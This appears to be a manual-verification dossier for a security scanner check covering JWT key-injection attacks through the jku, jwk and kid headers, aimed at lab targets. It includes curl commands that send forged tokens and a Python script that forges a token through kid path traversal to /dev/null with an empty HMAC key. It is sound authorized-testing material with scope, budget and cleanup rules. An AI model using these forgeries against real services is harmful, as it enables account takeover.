MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Check dossier — `jwt-key-injection` (jku / jwk / kid)

Classification: **critical**
Reason: `AUTHN` — every variant forges a token that the service would treat as
an authenticated identity. Nothing here runs from the scanner; the capability
list has no module for it on purpose.

Category: `AUTHN`
Draft/YAML: `not authored`
Scope line: a disposable lab account on a target you own or are explicitly
authorized to test (Web Security Academy instance, local container, or your
own staging). Never a shared, production or third-party account.

Context: the Academy's `jwt` category (8 labs) splits into header-trust
attacks: the verifier accepts a key reference the attacker controls instead of
pinning the key. Six PortSwigger lab bodies name `jku`, `jwk` or `kid`; the
pattern also appears 5 times in the Pentester Land corpus. `jwt_alg_none`
already covers the unsigned-token case and is gated; this dossier covers the
key-reference cases that `alg=none` cannot express.

## 1. What would be sent

You need a captured token from **your own** lab session, and its subject
(`sub`) from the payload. Decode it first:

```bash
TOKEN='<CAPTURED_TOKEN>'
echo "$TOKEN" | cut -d. -f1 | base64 -d 2>/dev/null; echo
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null; echo
```

Baseline — proves the route answers for the real session, so a later 200 is
not a public page:

```bash
curl -i -sS --max-time 10 '<MY_ACCOUNT_URL>' \
  -H "Cookie: session=<LAB_SESSION_COOKIE>"
```

Variant A — `jku` points at a JWKS you host. Publish a JWKS that contains
only your own public key, then mint a token signed with the matching private
key and `jku` set to that URL:

```bash
# operator-side, once: host https://<YOUR_HOST>/jwks.json with your own RSA key
curl -i -sS --max-time 10 '<MY_ACCOUNT_URL>' \
  -H "Cookie: session=<FORGED_TOKEN_FROM_OWN_KEY_WITH_JKU>"
```

Variant B — `jwk` embeds your public key in the token header itself. Mint the
token with the header `{"kid":"<CAPTURED_KID>","jwk":{...your public JWK...}}`
and the captured `sub`, signed with your private key:

```bash
curl -i -sS --max-time 10 '<MY_ACCOUNT_URL>' \
  -H "Cookie: session=<FORGED_TOKEN_WITH_EMBEDDED_JWK>"
```

Variant C — `kid` selects a symmetric key from the filesystem. Set
`{"alg":"HS256","kid":"../../../../dev/null"}` and sign the captured claims
with an empty HMAC key:

```bash
python3 - <<'PY'
import base64, hashlib, hmac, json
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
claims = json.loads('<CAPTURED_PAYLOAD_JSON>')
head = {"alg": "HS256", "kid": "../../../../dev/null", "typ": "JWT"}
signing = b64(json.dumps(head, separators=(',', ':')).encode()) + '.' + \
          b64(json.dumps(claims, separators=(',', ':')).encode())
sig = hmac.new(b'', signing.encode(), hashlib.sha256).digest()
print(signing + '.' + b64(sig))
PY
curl -i -sS --max-time 10 '<MY_ACCOUNT_URL>' \
  -H "Cookie: session=<TOKEN_PRINTED_ABOVE>"
```

Negative control before any variant: send a token with the same shape but a
key the verifier does **not** trust (your key, but `jku` pointing at a URL
that serves a different JWKS). It must be rejected, or the target is not
validating the reference at all.

## 2. Expected result if the target is weak

- The forged token's request answers `200` on the account route, and the body
  is the account page for the captured `sub` (not a login form, not a generic
  200 shell).
- For `jku`: the target fetches your JWKS. A request from the target's egress
  appears in your JWKS host's log — that log line is the strongest evidence,
  because it proves the reference was followed rather than ignored.
- For `jwk`: the body carries the same account identifiers as the baseline.
- For `kid`: `HS256` with an empty key is accepted where the baseline token
  was `RS256`; the status changes from `401/302` to `200`.
- The check would record `confirmed` only with: baseline 200, forged 200,
  identical account identity, and the negative control rejected.

## 3. Distinguishing a false positive

- A `200` that is the login page (the app redirects and returns 200 with a
  form) is not a bypass. Compare a stable identity field, not the status.
- A `jku` that is present in the header but ignored still gives `401`; a
  reflected header value in the response is not acceptance.
- A `kid` path that resolves to a file the process can read but whose
  contents are not a valid key fails signature verification — that is a
  negative, not a partial win.
- WAFs answer `200` with a challenge page; look for the account identity.
- Caches can serve the victim's own page to the same cookie; always send the
  forged token with a **fresh** cookie jar and no `Cookie` header from the
  captured session.

## 4. Limits and warnings

- Side effects: none on the target beyond read requests, but the forged token
  is a working credential if accepted — treat it as a secret, never paste it
  into a report, and let it expire or rotate the account afterwards.
- Use a disposable lab account and its own instance. Do not run variant C on
  a shared host: `kid` traversal reads files the process can reach.
- Cleanup: delete the JWKS you hosted, discard the tokens, log out the lab
  session.
- Request budget: 4 requests (baseline, negative control, one variant) per
  token; do not loop variants against a live account.

## 5. Raw evidence to keep

- The request line, target and status for baseline, control and variant.
- The decoded token header and the `sub` claim, with the signature removed.
- The JWKS host log line proving the fetch, when variant A is used.
- Timestamp and the authorization reference; redact cookies and tokens.

## 6. Reviewer sign-off (human)

- [ ] Request matches the stated scope and budget.
- [ ] Weak-vs-false-positive distinction is testable from one response.
- [ ] Side effects and cleanup are explicit.
- [ ] No auto-run path exists for this check in code or UI.

Operator notes:

```
<free text>
```
